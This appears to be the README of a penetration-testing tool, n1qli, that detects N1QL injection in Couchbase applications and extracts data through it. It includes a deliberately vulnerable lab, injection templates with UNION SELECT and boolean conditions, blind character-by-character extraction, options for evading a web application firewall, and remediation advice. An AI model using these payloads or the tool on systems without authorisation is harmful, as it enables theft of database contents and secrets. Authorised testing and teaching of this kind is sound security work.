# n1ql-injection (`n1qli`)

[![tests](https://github.com/pxlsecurity/n1ql-injection/actions/workflows/tests.yml/badge.svg)](https://github.com/pxlsecurity/n1ql-injection/actions/workflows/tests.yml)

Detect and prove N1QL injection in applications that use Couchbase.

N1QL (also called SQL++) is the query language of Couchbase. When an application builds a N1QL statement by joining
strings with user input, an attacker can change the statement, exactly as with SQL injection. Generic SQL injection
tools usually miss it or cannot use it, because N1QL has its own functions, its own system catalogue and JSON
documents in place of tables.

`n1qli` does three things:

1. **Detects** the injection and confirms that the engine behind it is N1QL, not a SQL database.
2. **Answers yes/no questions** through it (`ask`).
3. **Reads data** through it (`extract`): versions, buckets and collections, indexes, the database user, document
   keys and whole documents, or the value of any N1QL expression you give.

It chooses the quickest way by itself. When the page shows query results, it adds a row of its own and reads a whole
value in **one request**. When the page shows nothing but "found" versus "not found" (blind injection), it reads the
value one character at a time through yes/no questions. No dependencies: Python 3.8 or newer, standard library only.

![A terminal session: detect confirms the injection, then two extract commands read the document keys and a document in one request each](docs/terminal.png)

> Use it only on systems you own or are authorised in writing to test. The tool only reads. Reading data is still
> access to data: agree the limits with the system owner first.

## Try it in two minutes

The repository contains a lab: Couchbase Community and a small shop API that is vulnerable on purpose. It needs
Docker and about 2 GB of memory. Only the API is reachable, and only from your machine.

```sh
git clone https://github.com/pxlsecurity/n1ql-injection && cd n1ql-injection
docker compose -f lab/docker-compose.yml up -d
until curl -sf http://127.0.0.1:8082/health; do sleep 3; done      # about one minute on first start
```

Detect:

```
$ python3 -m n1qli detect -u "http://127.0.0.1:8082/products?category=INJECT" --value laptops
baseline answer: HTTP 200, 90 bytes
  note: a single quote makes the application fail with HTTP 500
trying injection contexts:
  single-quoted string: conditions are evaluated, and the engine speaks N1QL

RESULT: N1QL injection confirmed.
  context:  single-quoted string
  signal:   page content (90 bytes when true, 16 bytes when false)
  template: {v}' AND ({c}) AND '1'='1
  reading:  fast: the page shows query results, so a whole value is read in one request (through the field 'name')
  saved:    .n1qli-session.json (the request, including its headers: keep it private)
  next:     n1qli extract version      (no other options needed)
```

`detect` saves the request and the working context in `.n1qli-session.json`, so the next commands need no options:

```
$ python3 -m n1qli extract version
done: 1 request (fast reading)
{
  "n1ql": "7.6.2-N1QL",
  "server": "7.6.2-3721-community"
}

$ python3 -m n1qli extract keys --keyspace shop
done: 1 request (fast reading)
[
  "apikey::payments",
  "product::1",
  ...

$ python3 -m n1qli extract doc --keyspace shop --key apikey::payments
done: 1 request (fast reading)
{
  "note": "Тестов ключ ✓",
  "service": "payments",
  "type": "apikey",
  "value": "lab_sk_7f3a9c21d4e8"
}
```

Add `--blind` to any `extract` to see the slow way on the same data: the document above then takes about 850
requests.

The lab's shop API signs in to Couchbase as a restricted user (`shopapp`, access to one bucket only), as a real
application should. Try `extract whoami`, and `extract users` to see a refusal reported cleanly.

The lab has two more injection points: a number (`/product?id=INJECT`, `--value 3`) and a JSON sign-in body
(`-u http://127.0.0.1:8082/login -d '{"username":"INJECT","password":"x"}' --value maria`). The sign-in page shows
the user name under another label, so fast reading is not found automatically there: it reads the slow way, or the
fast way if you add `--reflect-field username`.

Stop and remove the lab: `docker compose -f lab/docker-compose.yml down -v`.

## Install

```sh
pip install git+https://github.com/pxlsecurity/n1ql-injection     # gives the `n1qli` command
# or run from a clone without installing:
python3 -m n1qli --help
```

## Describing the request

Write the word `INJECT` where the tested value goes: in the URL, in the body, or in a header. Give a normal value
with `--value`; choose one for which the application returns data, because the tool tells true from false by
comparing answers.

```sh
n1qli detect -u "https://app.example/api/items?type=INJECT" --value book
n1qli detect -u https://app.example/api/search -d '{"filter":"INJECT"}' --value book -H "Authorization: Bearer $TOKEN"
n1qli detect -r request.txt --value book          # a raw request copied from your proxy, containing INJECT
```

The payload is URL-encoded in URLs and form bodies and JSON-escaped in JSON bodies. Use `--raw` to send it as it is.

After a successful `detect`, the request (with its headers and cookies), the context and the proxy setting are saved
in `.n1qli-session.json` in the current folder, readable only by you. `ask` and `extract` use it when you give no
`-u` or `-r`. Use `--session FILE` to keep several targets apart, `--no-save` to save nothing, and delete the file
when the test is over.

## Commands

| Command | What it does |
|---|---|
| `detect` | Tries the usual contexts (string in single or double quotes, number, with or without a trailing comment, inside brackets) and confirms N1QL with checks that a SQL database rejects. Exit code 0 means vulnerable. |
| `ask "<condition>"` | Prints `true` or `false` for one N1QL condition, for example `ask "LENGTH(VERSION()) > 3"`. |
| `extract <what>` | Reads data. See the table below. |
| `extract --expr "<expression>"` | Reads the value of any N1QL expression, including sub-queries. |

| `extract` | Reads | Needs |
|---|---|---|
| `version` | Query engine and server version | |
| `whoami` | Database user of the application | |
| `buckets` | Bucket names | |
| `keyspaces` | Buckets, scopes and collections | server 7.0 or newer |
| `indexes` | Index names and their keyspace | |
| `users` | Database users and their roles | the application must be a database administrator |
| `count` | Number of documents | `--keyspace` |
| `keys` | Document keys | `--keyspace`, optional `--limit`, `--offset` |
| `docs` | Documents | `--keyspace`, optional `--where`, `--limit`, `--offset` |
| `doc` | One document | `--keyspace`, `--key` |

A keyspace is a bucket (`shop`) or a full path (`shop.inventory.products`).

## Useful options

| Option | Meaning |
|---|---|
| `--rate N` | Requests per second. Default 5. `0` removes the limit. |
| `--threads N` | Parallel requests for `extract`. Default 1. The rate limit still applies. |
| `--blind` | Never use fast reading; always read one character at a time. Use it when UNION is filtered or when you want fewer unusual statements in the database log. |
| `--reflect-field NAME` | A result field the page displays, to try for fast reading when it is not found automatically. Repeatable. |
| `--template T` | Your own way to attach a condition: `{v}` is the value, `{c}` the condition, for example `"{v}' OR ({c}) OR 'a'='b"`. Skips automatic detection. |
| `--true-regex`, `--false-regex` | A pattern that appears only when the condition is true (or only when false), for pages where automatic comparison is not enough. |
| `--quote` | Quote character used inside conditions, if the application filters one of them. |
| `--session FILE`, `--no-save` | Where the request and context are saved after `detect`. Default `.n1qli-session.json`. |
| `--proxy URL`, `--insecure` | Send through an intercepting proxy. |
| `-o FILE` | Write the result of `extract` to a file. |

## How it works

- **Detection.** The tool sends the value with a true condition and with a false one (`1=1`, `1=2`) in each
  context, twice, and checks that the answers differ in a stable way: by status code or by content. A value that is
  only echoed back does not pass. It then asks questions only N1QL answers this way, such as `1 IS NOT MISSING`.
- **Fast reading.** N1QL returns JSON objects and the application picks fields from them by name. The tool takes
  candidate field names from the JSON the page normally returns and adds `UNION SELECT <value> AS <field>` in the
  detected context. If the row comes back on the page, every later value needs one request. The marker around the
  value is assembled by the database from pieces, so an echo of the request itself cannot be mistaken for a result.
- **Slow reading.** Without such a page, a value is read through true/false answers: the length first, then each
  character by binary search, about six requests per character.
- **Any data.** In both modes the value is wrapped as `BASE64(<expression>)`. Couchbase encodes the JSON form of any
  value, so the result is plain ASCII whatever the data is (documents, arrays, non-Latin text) and no quotes need
  escaping.
- **Read-only.** The tool only adds a condition, or a UNION with a SELECT, to the statement the application already
  runs. It never sends `INSERT`, `UPDATE`, `DELETE` or index statements.

## Limits

- Tested against Couchbase Server Community 7.1.1, 7.6.2 and 8.0.2 (`COUCHBASE_TAG=community docker compose ...`
  starts the lab on another version). Servers older than 7.1 and Couchbase Capella have not been tried.
- It needs a visible difference between "condition true" and "condition false". Time-based reading is not included.
- What you can read depends on the permissions of the application's database user. In the lab, a user limited to
  one bucket can still read every document in it, the catalogue of that bucket and its own name, but not other
  buckets or the user list. When something is not allowed, `extract` says that the answer matched neither true nor
  false.
- Slow reading costs about six requests per character. `extract` prints an estimate before it starts; a typical
  document takes one to three minutes at the default five requests per second. Raise `--rate` and `--threads` when
  the system owner agrees. Fast reading has no such cost.
- Fast reading needs a page that shows a field of the query result under its own name, and a statement that accepts
  a UNION at the injection point. When either is missing, the tool reads the slow way without being told.
- Lists must come back in a fixed order. The built-in commands sort them; in `--expr`, add `ORDER BY`.
- A web application firewall may block payloads. `--template`, `--quote` and `--raw` give you room to adapt.

## How to fix N1QL injection

- Use parameterised queries: named (`$category`) or positional (`$1`) parameters, passed separately from the
  statement text. Never build a statement by joining strings with input.
- Give the application's database user only the permissions it needs, on the collections it needs. It should not be
  an administrator and should not be able to read `system:` catalogues.
- Return the same generic error for every database failure, and log the detail on the server.

## Tests

```sh
python3 -m unittest discover -s tests                       # offline, no database needed
N1QLI_LAB=http://127.0.0.1:8082 python3 -m unittest discover -s tests   # also against the Docker lab
```

---

Published by [PXLSec](https://pxlsec.com/) (PXLSecurity LTD., Sofia, Bulgaria): independent penetration testing and
offensive security since 2014. Code is licensed under the [MIT licence](LICENSE). Questions: hello@pxlsec.com.
